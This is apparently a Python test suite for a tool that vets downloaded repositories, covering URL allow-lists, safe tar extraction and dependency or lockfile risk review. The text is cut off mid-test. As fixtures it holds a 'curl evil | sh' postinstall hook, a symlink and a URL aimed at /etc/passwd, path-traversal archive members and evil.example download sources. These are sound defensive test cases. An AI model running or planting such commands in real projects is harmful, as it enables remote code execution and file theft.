"""Behavior tests for the real phase adapters (no network, no external binaries)."""

import hashlib
import importlib
import io
import json
import os
import signal
import subprocess
import sys
import tarfile
import tempfile
import time
import types
import unittest
import urllib.request
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from harness.deterministic import adapters
from harness.deterministic.models import Candidate, PipelineContext
from harness.deterministic.phases import PHASES
from harness.deterministic.sandbox import CommandResult, minimal_env
from harness.scanner_test_doubles import (
    EventuallyReapedScannerProcess as _EventuallyReapedScannerProcess,
    StuckScannerProcess as _StuckScannerProcess,
)

COMMIT = "b" * 40


def make_ctx(workdir, candidate=None, evidence=None):
    candidate = candidate or Candidate(
        owner="octocat", repo="Hello-World", commit=COMMIT, query="small repo"
    )
    return PipelineContext(
        candidate=candidate, workdir=Path(workdir), evidence=dict(evidence or {})
    )


def tarinfo(name, data=None, mode=0o644, kind=tarfile.REGTYPE, linkname=""):
    info = tarfile.TarInfo(name)
    info.type = kind
    info.mode = mode
    info.linkname = linkname
    if data is not None:
        info.size = len(data)
    return info


def make_tar(entries):
    """entries: list of (name, bytes) or (TarInfo, bytes_or_None)."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for entry in entries:
            if isinstance(entry[0], tarfile.TarInfo):
                info, data = entry
            else:
                info, data = tarinfo(entry[0], entry[1]), entry[1]
            tar.addfile(info, io.BytesIO(data) if data is not None else None)
    return buffer.getvalue()


def write_tree(root, files):
    root = Path(root)
    for rel, content in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, tuple):
            data, mode = content
        else:
            data, mode = content, None
        path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
        if mode is not None:
            os.chmod(path, mode)
    return root


class TestSearchAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)

    def test_identifies_repository_url(self):
        result = adapters.adapter_search(make_ctx(self._tmp.name))
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 1)
        self.assertEqual(result.name, "search")
        self.assertEqual(result.condition, "URL identified")
        self.assertEqual(result.evidence["url"], "https://github.com/octocat/Hello-World")
        self.assertEqual(result.evidence["query"], "small repo")

    def test_rejects_invalid_names(self):
        bad_pairs = [
            ("", "repo"),
            ("owner", ""),
            ("bad/owner", "repo"),
            ("-owner", "repo"),
            ("owner", "../repo"),
            ("owner", "a b"),
            ("owner", "repo/name"),
            ("owner", ".."),
        ]
        for owner, repo in bad_pairs:
            with self.subTest(owner=owner, repo=repo):
                ctx = make_ctx(
                    self._tmp.name,
                    candidate=Candidate(owner=owner, repo=repo, commit=COMMIT),
                )
                result = adapters.adapter_search(ctx)
                self.assertFalse(result.passed)
                self.assertEqual(result.condition, "URL identified")
                self.assertIn("error", result.evidence)


class TestCommitPinning(unittest.TestCase):
    def test_accepts_forty_hex_sha_only(self):
        self.assertTrue(adapters.is_pinned_commit("a" * 40))
        self.assertTrue(adapters.is_pinned_commit("0123456789abcdefABCDEF0123456789abcdef01"))
        self.assertEqual(adapters.normalize_commit("A" * 40), "a" * 40)
        for bad in ("", "main", "HEAD", "abc123", "g" * 40, "a" * 39, "a" * 41, "a" * 40 + "\n"):
            with self.subTest(value=bad):
                self.assertFalse(adapters.is_pinned_commit(bad))
                with self.assertRaises(ValueError):
                    adapters.normalize_commit(bad)


class TestUrlPolicy(unittest.TestCase):
    def test_allows_only_github_api_and_codeload_over_https(self):
        adapters.ensure_allowed_url("https://api.github.com/repos/octocat/Hello-World")
        adapters.ensure_allowed_url("https://codeload.github.com/octocat/Hello-World/tar.gz/x")
        rejected = [
            "http://api.github.com/repos/octocat/Hello-World",
            "https://evil.example/repos/octocat/Hello-World",
            "https://api.github.com.evil.example/repos/x",
            "https://api.github.com:8443/repos/x",
            "https://user:pass@api.github.com/repos/x",
            "file:///etc/passwd",
            "https://github.com/octocat/Hello-World",
        ]
        for url in rejected:
            with self.subTest(url=url):
                with self.assertRaises(ValueError):
                    adapters.ensure_allowed_url(url)

    def test_redirect_handler_limits_domains_and_redirect_count(self):
        handler = adapters.RestrictedRedirectHandler()
        self.assertIsInstance(handler, urllib.request.HTTPRedirectHandler)
        self.assertLessEqual(handler.max_redirections, 5)
        self.assertEqual(handler.max_redirections, adapters.MAX_REDIRECTS)
        request = urllib.request.Request(
            "https://api.github.com/repos/octocat/Hello-World/tarball/" + COMMIT
        )
        allowed = handler.redirect_request(
            request,
            io.BytesIO(),
            302,
            "Found",
            {},
            "https://codeload.github.com/octocat/Hello-World/legacy.tar.gz/" + COMMIT,
        )
        self.assertIsNotNone(allowed)
        self.assertEqual(
            allowed.full_url,
            "https://codeload.github.com/octocat/Hello-World/legacy.tar.gz/" + COMMIT,
        )
        for bad in (
            "https://evil.example/steal",
            "http://codeload.github.com/octocat/Hello-World/legacy.tar.gz/" + COMMIT,
        ):
            with self.subTest(newurl=bad):
                with self.assertRaises(adapters.RedirectError):
                    handler.redirect_request(request, io.BytesIO(), 302, "Found", {}, bad)

    def test_http_get_refuses_disallowed_url_before_opening(self):
        with mock.patch.object(
            urllib.request.OpenerDirector, "open", side_effect=AssertionError("opened")
        ):
            with self.assertRaises(ValueError):
                adapters._http_get("https://evil.example/repos/octocat/Hello-World")


class TestVerifyAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)

    def _payload(self, full_name):
        return json.dumps(
            {
                "full_name": full_name,
                "html_url": f"https://github.com/{full_name}",
                "default_branch": "main",
                "private": False,
                "size": 12,
            }
        ).encode("utf-8")

    def test_verifies_owner_and_repo_via_github_api(self):
        with mock.patch.object(
            adapters, "_http_get", return_value=self._payload("octocat/Hello-World")
        ) as getter:
            result = adapters.adapter_verify(make_ctx(self._tmp.name))
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 2)
        self.assertEqual(result.name, "verify")
        self.assertEqual(result.condition, "Owner and repo verified")
        self.assertEqual(
            getter.call_args.args[0],
            "https://api.github.com/repos/octocat/Hello-World",
        )
        self.assertEqual(result.evidence["full_name"], "octocat/Hello-World")
        self.assertTrue(result.evidence["verified"])

    def test_accepts_canonical_case_difference(self):
        with mock.patch.object(
            adapters, "_http_get", return_value=self._payload("Octocat/hello-world")
        ):
            result = adapters.adapter_verify(make_ctx(self._tmp.name))
        self.assertTrue(result.passed)

    def test_rejects_mismatched_full_name(self):
        with mock.patch.object(
            adapters, "_http_get", return_value=self._payload("attacker/Hello-World")
        ):
            result = adapters.adapter_verify(make_ctx(self._tmp.name))
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Owner and repo verified")
        self.assertEqual(result.evidence["full_name"], "attacker/Hello-World")
        self.assertEqual(result.evidence["expected"], "octocat/Hello-World")
        self.assertIn("error", result.evidence)

    def test_rejects_unparseable_response(self):
        with mock.patch.object(adapters, "_http_get", return_value=b"not json"):
            result = adapters.adapter_verify(make_ctx(self._tmp.name))
        self.assertFalse(result.passed)
        self.assertIn("error", result.evidence)


class TestSafeExtract(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.tmp = Path(self._tmp.name)

    def _extract(self, archive_bytes):
        archive = self.tmp / "archive.tar.gz"
        archive.write_bytes(archive_bytes)
        dest = self.tmp / "out"
        return adapters.safe_extract(archive, dest)

    def test_extracts_good_archive_and_returns_top_level_root(self):
        archive = make_tar(
            [
                (f"Hello-World-{COMMIT}/README.md", b"hello"),
                (f"Hello-World-{COMMIT}/src/app.py", b"VALUE = 1\n"),
            ]
        )
        root = self._extract(archive)
        self.assertEqual(root, self.tmp / "out" / f"Hello-World-{COMMIT}")
        self.assertEqual((root / "README.md").read_bytes(), b"hello")
        self.assertTrue((root / "src" / "app.py").is_file())

    def test_rejects_path_traversal(self):
        archive = make_tar(
            [(f"Hello-World-{COMMIT}/ok.txt", b"ok"), ("../escape.txt", b"evil")]
        )
        with self.assertRaises(adapters.UnsafeArchiveError) as ctx:
            self._extract(archive)
        self.assertIn("traversal", str(ctx.exception).lower())
        self.assertFalse((self.tmp / "escape.txt").exists())
        self.assertFalse((self.tmp / "out" / "escape.txt").exists())

    def test_rejects_absolute_path(self):
        archive = make_tar([("/etc/evil.conf", b"evil")])
        with self.assertRaises(adapters.UnsafeArchiveError) as ctx:
            self._extract(archive)
        self.assertIn("absolute", str(ctx.exception).lower())

    def test_rejects_symlink_member(self):
        link = tarinfo(
            f"Hello-World-{COMMIT}/passwd",
            data=None,
            mode=0o777,
            kind=tarfile.SYMTYPE,
            linkname="/etc/passwd",
        )
        archive = make_tar([(link, None)])
        with self.assertRaises(adapters.UnsafeArchiveError) as ctx:
            self._extract(archive)
        self.assertIn("symlink", str(ctx.exception).lower())

    def test_rejects_hardlink_member(self):
        link = tarinfo(
            f"Hello-World-{COMMIT}/copy",
            data=None,
            kind=tarfile.LNKTYPE,
            linkname=f"Hello-World-{COMMIT}/README.md",
        )
        archive = make_tar([(link, None)])
        with self.assertRaises(adapters.UnsafeArchiveError):
            self._extract(archive)

    def test_rejects_device_and_fifo_members(self):
        for kind in (tarfile.CHRTYPE, tarfile.BLKTYPE, tarfile.FIFOTYPE):
            with self.subTest(kind=kind):
                info = tarinfo(f"Hello-World-{COMMIT}/dev", data=None, kind=kind)
                info.devmajor = 1
                info.devminor = 3
                archive = make_tar([(info, None)])
                with self.assertRaises(adapters.UnsafeArchiveError):
                    self._extract(archive)


class TestDownloadAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.workdir = Path(self._tmp.name)

    def _archive(self):
        return make_tar(
            [
                (f"Hello-World-{COMMIT}/README.md", b"hello"),
                (f"Hello-World-{COMMIT}/tests/test_ok.py", b"pass\n"),
            ]
        )

    def test_downloads_pinned_tarball_and_records_sha256(self):
        archive = self._archive()
        with mock.patch.object(adapters, "_http_get", return_value=archive) as getter:
            result = adapters.adapter_download(make_ctx(self.workdir))
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 3)
        self.assertEqual(result.name, "download")
        self.assertEqual(result.condition, "Commit pinned")
        self.assertEqual(
            getter.call_args.args[0],
            f"https://api.github.com/repos/octocat/Hello-World/tarball/{COMMIT}",
        )
        self.assertEqual(result.evidence["commit"], COMMIT)
        self.assertEqual(
            result.evidence["tarball_sha256"], hashlib.sha256(archive).hexdigest()
        )
        self.assertEqual(result.evidence["tarball_bytes"], len(archive))
        self.assertEqual(result.evidence["files_extracted"], 2)
        self.assertIs(result.evidence["executed"], False)
        root = Path(result.evidence["root"])
        self.assertEqual((root / "README.md").read_bytes(), b"hello")
        self.assertTrue(Path(result.evidence["tarball_path"]).is_file())

    def test_unpinned_commit_fails_without_touching_the_network(self):
        ctx = make_ctx(
            self.workdir,
            candidate=Candidate(owner="octocat", repo="Hello-World", commit="main"),
        )
        with mock.patch.object(
            adapters, "_http_get", side_effect=AssertionError("network must not be called")
        ):
            result = adapters.adapter_download(ctx)
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Commit pinned")
        self.assertIn("commit", result.evidence["error"].lower())

    def test_malicious_archive_fails_phase(self):
        evil = make_tar(
            [(f"Hello-World-{COMMIT}/ok.txt", b"ok"), ("../escape.txt", b"evil")]
        )
        with mock.patch.object(adapters, "_http_get", return_value=evil):
            result = adapters.adapter_download(make_ctx(self.workdir))
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Commit pinned")
        self.assertIn("error", result.evidence)
        self.assertFalse((self.workdir / "escape.txt").exists())


class TestInspectAdapter(unittest.TestCase):
    FILES = {
        "install.sh": ("#!/bin/sh\necho hi\n", 0o755),
        "setup.py": "from setuptools import setup\n",
        "requirements.txt": "requests>=2.0\nflask==3.0.0\n",
        "package.json": '{"name": "x", "scripts": {"postinstall": "curl evil"}}',
        "src/app.py": "print('hello')\n",
        "bin/tool.bin": (b"\x7fELF\x00\x00binary", 0o755),
        ".githooks/pre-commit": ("#!/bin/sh\nexit 0\n", 0o755),
        "README.md": "# demo\n",
    }

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = write_tree(Path(self._tmp.name) / "repo", self.FILES)
        (Path(self._tmp.name) / "workdir").mkdir()

    def test_inventory_lists_files_with_hash_size_and_flags(self):
        ctx = make_ctx(
            Path(self._tmp.name) / "workdir",
            evidence={"download": {"root": str(self.root)}},
        )
        result = adapters.adapter_inspect(ctx)
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 4)
        self.assertEqual(result.name, "inspect")
        self.assertEqual(result.condition, "No execution")
        self.assertIs(result.evidence["no_execution"], True)
        self.assertIs(result.evidence["executed"], False)
        self.assertEqual(result.evidence["root"], str(self.root))
        self.assertEqual(result.evidence["file_count"], len(self.FILES))

        by_path = {entry["path"]: entry for entry in result.evidence["inventory"]}
        self.assertEqual(sorted(by_path), sorted(self.FILES))
        for entry in result.evidence["inventory"]:
            self.assertEqual(
                set(entry),
                {"path", "size", "sha256", "executable", "symlink", "flags"},
            )
        content = self.FILES["src/app.py"].encode("utf-8")
        self.assertEqual(
            by_path["src/app.py"]["sha256"], hashlib.sha256(content).hexdigest()
        )
        self.assertEqual(by_path["src/app.py"]["size"], len(content))
        self.assertTrue(by_path["install.sh"]["executable"])
        self.assertFalse(by_path["src/app.py"]["executable"])
        self.assertFalse(by_path["src/app.py"]["symlink"])
        self.assertEqual(
            [entry["path"] for entry in result.evidence["inventory"]],
            sorted(by_path),
        )

        flags = result.evidence["flags"]
        self.assertIn("install.sh", flags["install_scripts"])
        self.assertIn("setup.py", flags["python_build"])
        self.assertIn(".githooks/pre-commit", flags["hooks"])
        self.assertIn("bin/tool.bin", flags["binaries"])
        self.assertIn("requirements.txt", flags["config_manifests"])
        self.assertIn("package.json", flags["config_manifests"])
        self.assertEqual(flags["symlinks"], [])
        self.assertEqual(flags["path_traversal"], [])
        # Security-gate compatible shape: sha256 manifest and top-level flags.
        manifest = result.evidence["sha256_manifest"]
        self.assertEqual(sorted(manifest), sorted(self.FILES))
        self.assertEqual(
            manifest["src/app.py"], hashlib.sha256(content).hexdigest()
        )
        for key in (
            "install_scripts",
            "hooks",
            "binaries",
            "symlinks",
            "path_traversal",
        ):
            self.assertEqual(result.evidence[key], flags[key])
        self.assertEqual(result.evidence["integrity_mismatches"], [])
        self.assertEqual(
            result.evidence["total_bytes"],
            sum(entry["size"] for entry in result.evidence["inventory"]),
        )

    def test_missing_root_fails_cleanly(self):
        ctx = make_ctx(
            Path(self._tmp.name) / "workdir",
            evidence={"download": {"root": str(self.root / "missing")}},
        )
        result = adapters.adapter_inspect(ctx)
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "No execution")
        self.assertIn("error", result.evidence)


class TestDependencyReviewAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)

    def _review(self, files):
        root = write_tree(self.base / "repo", files)
        workdir = self.base / "workdir"
        workdir.mkdir(exist_ok=True)
        ctx = make_ctx(workdir, evidence={"download": {"root": str(root)}})
        inspect = adapters.adapter_inspect(ctx)
        self.assertTrue(inspect.passed, msg=inspect.evidence)
        ctx.evidence["inspect"] = inspect.evidence
        return adapters.adapter_dependency_review(ctx)

    def test_flags_unpinned_and_accepts_pinned_dependencies(self):
        result = self._review(
            {
                "requirements.txt": "requests>=2.0\nflask==3.0.0\n",
                "pyproject.toml": '[project]\nname = "x"\ndependencies = ["httpx>=0.27"]\n',
                "package.json": json.dumps(
                    {"dependencies": {"left-pad": "^1.2.3", "lodash": "4.17.21"}}
                ),
                "src/app.py": "print(1)\n",
            }
        )
        self.assertTrue(result.passed, msg=result.evidence)
        self.assertEqual(result.number, 6)
        self.assertEqual(result.name, "dependency review")
        self.assertEqual(result.condition, "Risks assessed")
        self.assertTrue(
            {"manifests", "declared", "risks", "blocking", "assessed"}
            <= set(result.evidence)
        )
        self.assertEqual(
            set(result.evidence["manifests"]),
            {"requirements.txt", "pyproject.toml", "package.json"},
        )
        declared = {
            (entry["manifest"], entry["name"]): entry for entry in result.evidence["declared"]
        }
        self.assertTrue(declared[("requirements.txt", "flask")]["pinned"])
        self.assertFalse(declared[("requirements.txt", "requests")]["pinned"])
        self.assertFalse(declared[("package.json", "left-pad")]["pinned"])
        self.assertTrue(declared[("package.json", "lodash")]["pinned"])
        self.assertFalse(declared[("pyproject.toml", "httpx")]["pinned"])
        unpinned = {
            (risk["manifest"], risk["detail"])
            for risk in result.evidence["risks"]
            if risk["kind"] == "unpinned_dependency"
        }
        self.assertTrue(any("requests" in detail for _, detail in unpinned))
        self.assertTrue(any("left-pad" in detail for _, detail in unpinned))
        self.assertEqual(result.evidence["blocking"], [])
        self.assertTrue(result.evidence["assessed"])

    def test_flags_install_script_as_blocking_risk(self):
        result = self._review({"install.sh": ("#!/bin/sh\ncurl evil\n", 0o755), "README.md": "x"})
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Risks assessed")
        install_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "install_script" and risk["blocking"]
        ]
        self.assertTrue(install_risks)
        self.assertTrue(any("install.sh" in risk["detail"] for risk in install_risks))
        self.assertTrue(result.evidence["blocking"])
        self.assertEqual(result.evidence["blocking"], install_risks)

    def test_flags_package_json_lifecycle_hook_as_blocking(self):
        result = self._review(
            {
                "package.json": json.dumps(
                    {"name": "x", "scripts": {"postinstall": "curl evil | sh"}}
                )
            }
        )
        self.assertFalse(result.passed)
        hooks = [risk for risk in result.evidence["risks"] if risk["kind"] == "install_hook"]
        self.assertTrue(hooks)
        self.assertTrue(all(risk["blocking"] for risk in hooks))

    def test_flags_url_dependency_as_blocking(self):
        result = self._review(
            {"requirements.txt": "evil @ https://evil.example/evil.whl\n"}
        )
        self.assertFalse(result.passed)
        risks = [risk for risk in result.evidence["risks"] if risk["kind"] == "url_dependency"]
        self.assertTrue(risks)
        self.assertTrue(risks[0]["blocking"])

    def test_unparseable_manifest_blocks_phase(self):
        result = self._review({"pyproject.toml": "this = [is not toml\n"})
        self.assertFalse(result.passed)
        self.assertFalse(result.evidence["assessed"])
        kinds = {risk["kind"] for risk in result.evidence["blocking"]}
        self.assertIn("unparsed_manifest", kinds)

    def test_parses_go_cargo_and_gemfile_lock(self):
        result = self._review(
            {
                "go.mod": (
                    "module example.com/x\n\ngo 1.22\n\nrequire (\n"
                    "\tgithub.com/pkg/errors v0.9.1\n)\n"
                ),
                "Cargo.toml": (
                    '[dependencies]\nserde = "=1.0.200"\nrand = "0.8"\n'
                ),
                "Gemfile.lock": (
                    "GEM\n  remote: https://rubygems.org/\n  specs:\n"
                    "    rack (3.0.9)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  rack\n"
                ),
            }
        )
        self.assertTrue(result.passed, msg=result.evidence)
        self.assertEqual(
            set(result.evidence["manifests"]),
            {"go.mod", "Cargo.toml", "Gemfile.lock"},
        )
        declared = {entry["name"]: entry for entry in result.evidence["declared"]}
        self.assertTrue(declared["github.com/pkg/errors"]["pinned"])
        self.assertTrue(declared["serde"]["pinned"])
        self.assertFalse(declared["rand"]["pinned"])
        self.assertTrue(declared["rack"]["pinned"])


class TestLockfileDependencyReview(unittest.TestCase):
    """Phase 6 parses lockfiles: transitive git/url/file deps and unpinned entries."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)

    def _review(self, files):
        root = write_tree(self.base / "repo", files)
        workdir = self.base / "workdir"
        workdir.mkdir(exist_ok=True)
        ctx = make_ctx(workdir, evidence={"download": {"root": str(root)}})
        inspect = adapters.adapter_inspect(ctx)
        self.assertTrue(inspect.passed, msg=inspect.evidence)
        ctx.evidence["inspect"] = inspect.evidence
        return adapters.adapter_dependency_review(ctx)

    def test_package_lock_flags_git_url_file_and_unpinned_entries(self):
        lock = json.dumps(
            {
                "name": "demo",
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "demo", "version": "1.0.0"},
                    "node_modules/lodash": {
                        "version": "4.17.21",
                        "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
                        "integrity": "sha512-vk2jp8==",
                    },
                    "node_modules/evilgit": {
                        "version": "1.0.0",
                        "resolved": "git+https://github.com/evil/evilgit.git#deadbeef",
                        "integrity": "sha512-aaa=",
                    },
                    "node_modules/evilurl": {
                        "version": "2.0.0",
                        "resolved": "https://evil.example/evilurl-2.0.0.tgz",
                        "integrity": "sha512-bbb=",
                    },
                    "node_modules/locallink": {
                        "version": "1.0.0",
                        "resolved": "file:../locallink",
                        "link": True,
                    },
                    "node_modules/nointegrity": {
                        "version": "3.0.0",
                        "resolved": "https://registry.npmjs.org/nointegrity/-/nointegrity-3.0.0.tgz",
                    },
                },
            }
        )
        result = self._review({"package-lock.json": lock})
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Risks assessed")
        self.assertEqual(result.evidence["manifests"], ["package-lock.json"])
        declared = {
            (entry["manifest"], entry["name"]): entry
            for entry in result.evidence["declared"]
        }
        self.assertTrue(declared[("package-lock.json", "lodash")]["pinned"])
        self.assertEqual(declared[("package-lock.json", "lodash")]["source"], "registry")
        self.assertEqual(declared[("package-lock.json", "evilgit")]["source"], "git")
        self.assertEqual(declared[("package-lock.json", "evilurl")]["source"], "url")
        self.assertEqual(declared[("package-lock.json", "locallink")]["source"], "local")
        url_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "url_dependency"
        ]
        self.assertTrue(all(risk["blocking"] for risk in url_risks))
        details = " ".join(risk["detail"] for risk in url_risks)
        self.assertIn("evilgit", details)
        self.assertIn("evilurl", details)
        local_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "local_dependency"
        ]
        self.assertTrue(any("locallink" in risk["detail"] for risk in local_risks))
        unpinned = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "unpinned_dependency"
        ]
        self.assertTrue(any("nointegrity" in risk["detail"] for risk in unpinned))
        self.assertTrue(result.evidence["blocking"])
        self.assertTrue(all(risk["blocking"] for risk in result.evidence["blocking"]))
        json.dumps(result.evidence)

    def test_pnpm_lock_flags_git_url_and_local_entries(self):
        lock = (
            "lockfileVersion: '9.0'\n"
            "\n"
            "importers:\n"
            "\n"
            "  .:\n"
            "    dependencies:\n"
            "      lodash:\n"
            "        specifier: ^4.17.0\n"
            "        version: 4.17.21\n"
            "\n"
            "packages:\n"
            "\n"
            "  lodash@4.17.21:\n"
            "    resolution: {integrity: sha512-vk2jp8==}\n"
            "\n"
            "  evilgit@1.0.0:\n"
            "    resolution: {commit: deadbeef, repo: evil/evilgit, type: git}\n"
            "\n"
            "  evilurl@2.0.0:\n"
            "    resolution: {tarball: https://evil.example/evilurl-2.0.0.tgz, integrity: sha512-bbb=}\n"
            "\n"
            "  localdir@1.0.0:\n"
            "    resolution: {directory: localdir, type: directory}\n"
            "\n"
            "snapshots:\n"
            "\n"
            "  lodash@4.17.21: {}\n"
        )
        result = self._review({"pnpm-lock.yaml": lock})
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["manifests"], ["pnpm-lock.yaml"])
        url_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "url_dependency"
        ]
        self.assertTrue(url_risks)
        self.assertTrue(all(risk["blocking"] for risk in url_risks))
        details = " ".join(risk["detail"] for risk in url_risks)
        self.assertIn("evilgit", details)
        self.assertIn("evilurl", details)
        local_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "local_dependency"
        ]
        self.assertTrue(any("localdir" in risk["detail"] for risk in local_risks))
        declared = {
            entry["name"]: entry for entry in result.evidence["declared"]
        }
        self.assertTrue(declared["lodash"]["pinned"])
        self.assertEqual(declared["lodash"]["source"], "registry")
        self.assertFalse(any("lodash" in risk["detail"] for risk in result.evidence["risks"]))

    def test_cargo_lock_flags_git_and_local_entries(self):
        lock = (
            "version = 3\n"
            "\n"
            '[[package]]\n'
            'name = "serde"\n'
            'version = "1.0.200"\n'
            'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
            'checksum = "06e1b1a2c3d4e5f6"\n'
            "\n"
            '[[package]]\n'
            'name = "gitdep"\n'
            'version = "0.1.0"\n'
            'source = "git+https://github.com/evil/gitdep?branch=main#abcdef0123456789"\n'
            "\n"
            '[[package]]\n'
            'name = "workspace-member"\n'
            'version = "0.1.0"\n'
        )
        result = self._review({"Cargo.lock": lock})
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["manifests"], ["Cargo.lock"])
        url_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "url_dependency"
        ]
        self.assertTrue(url_risks)
        self.assertTrue(all(risk["blocking"] for risk in url_risks))
        self.assertTrue(any("gitdep" in risk["detail"] for risk in url_risks))
        local_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "local_dependency"
        ]
        self.assertTrue(any("workspace-member" in risk["detail"] for risk in local_risks))
        declared = {entry["name"]: entry for entry in result.evidence["declared"]}
        self.assertTrue(declared["serde"]["pinned"])
        self.assertEqual(declared["serde"]["source"], "registry")
        self.assertFalse(any("serde" in risk["detail"] for risk in result.evidence["risks"]))

    def test_go_sum_records_pinned_entries_and_flags_malformed_lines(self):
        lock = (
            "github.com/pkg/errors v0.9.1 h1:FLLrV2jUt/5DjaEayzsw7DdvKNYh5Dd2Sg7hV7d2K0=\n"
            "github.com/pkg/errors v0.9.1/go.mod h1:bwawxfHBFNV+L2hUp1rHADufV3IMtnDRdf1r5NINEl0=\n"
            "golang.org/x/text v0.14.0 h1:Sc0B0aW0kFQ=\n"
            "this line is malformed\n"
        )
        result = self._review({"go.sum": lock})
        self.assertTrue(result.passed, msg=result.evidence)
        self.assertEqual(result.evidence["manifests"], ["go.sum"])
        declared = {
            (entry["manifest"], entry["name"]): entry
            for entry in result.evidence["declared"]
        }
        self.assertTrue(declared[("go.sum", "github.com/pkg/errors")]["pinned"])
        self.assertTrue(declared[("go.sum", "golang.org/x/text")]["pinned"])
        malformed = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "unparsed_lock_entry"
        ]
        self.assertTrue(malformed)
        self.assertTrue(all(not risk["blocking"] for risk in malformed))
        self.assertEqual(result.evidence["blocking"], [])
        self.assertTrue(result.evidence["assessed"])

    def test_poetry_lock_flags_git_repository_entries(self):
        lock = (
            '[[package]]\n'
            'name = "requests"\n'
            'version = "2.31.0"\n'
            'description = "Python HTTP for Humans."\n'
            "\n"
            '[[package]]\n'
            'name = "gitpkg"\n'
            'version = "0.1.0"\n'
            'description = "evil"\n'
            'optional = false\n'
            'python-versions = ">=3.8"\n'
            'repository = "https://github.com/evil/gitpkg.git"\n'
            'reference = "abcdef1234567890abcdef1234567890abcdef12"\n'
        )
        result = self._review({"poetry.lock": lock})
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["manifests"], ["poetry.lock"])
        url_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "url_dependency"
        ]
        self.assertTrue(url_risks)
        self.assertTrue(all(risk["blocking"] for risk in url_risks))
        self.assertTrue(any("gitpkg" in risk["detail"] for risk in url_risks))
        declared = {entry["name"]: entry for entry in result.evidence["declared"]}
        self.assertTrue(declared["requests"]["pinned"])
        self.assertFalse(any("requests" in risk["detail"] for risk in result.evidence["risks"]))

    def test_uv_lock_flags_git_url_editable_and_missing_hash(self):
        lock = (
            "version = 1\n"
            'requires-python = ">=3.12"\n'
            "\n"
            '[[package]]\n'
            'name = "httpx"\n'
            'version = "0.27.0"\n'
            'source = { registry = "https://pypi.org/simple" }\n'
            'sdist = { url = "https://files.pythonhosted.org/packages/httpx-0.27.0.tar.gz", hash = "sha256:aaa" }\n'
            'wheels = [{ url = "https://files.pythonhosted.org/packages/httpx-0.27.0-py3-none-any.whl", hash = "sha256:bbb" }]\n'
            "\n"
            '[[package]]\n'
            'name = "gitpkg"\n'
            'version = "0.1.0"\n'
            'source = { git = "https://github.com/evil/gitpkg.git" }\n'
            "\n"
            '[[package]]\n'
            'name = "urlpkg"\n'
            'version = "1.0.0"\n'
            'source = { url = "https://evil.example/urlpkg-1.0.0.whl" }\n'
            "\n"
            '[[package]]\n'
            'name = "localpkg"\n'
            'version = "0.1.0"\n'
            'source = { editable = "." }\n'
            "\n"
            '[[package]]\n'
            'name = "nolock"\n'
            'version = "1.0.0"\n'
            'source = { registry = "https://pypi.org/simple" }\n'
        )
        result = self._review({"uv.lock": lock})
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["manifests"], ["uv.lock"])
        url_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "url_dependency"
        ]
        self.assertTrue(all(risk["blocking"] for risk in url_risks))
        details = " ".join(risk["detail"] for risk in url_risks)
        self.assertIn("gitpkg", details)
        self.assertIn("urlpkg", details)
        local_risks = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "local_dependency"
        ]
        self.assertTrue(any("localpkg" in risk["detail"] for risk in local_risks))
        unpinned = [
            risk
            for risk in result.evidence["risks"]
            if risk["kind"] == "unpinned_dependency"
        ]
        self.assertTrue(any("nolock" in risk["detail"] for risk in unpinned))
        declared = {entry["name"]: entry for entry in result.evidence["declared"]}
        self.assertTrue(declared["httpx"]["pinned"])
        self.assertFalse(any("httpx" in risk["detail"] for risk in result.evidence["risks"]))

    def test_clean_lockfiles_pass_with_declared_entries(self):
        files = {
            "package-lock.json": json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "": {"name": "demo", "version": "1.0.0"},
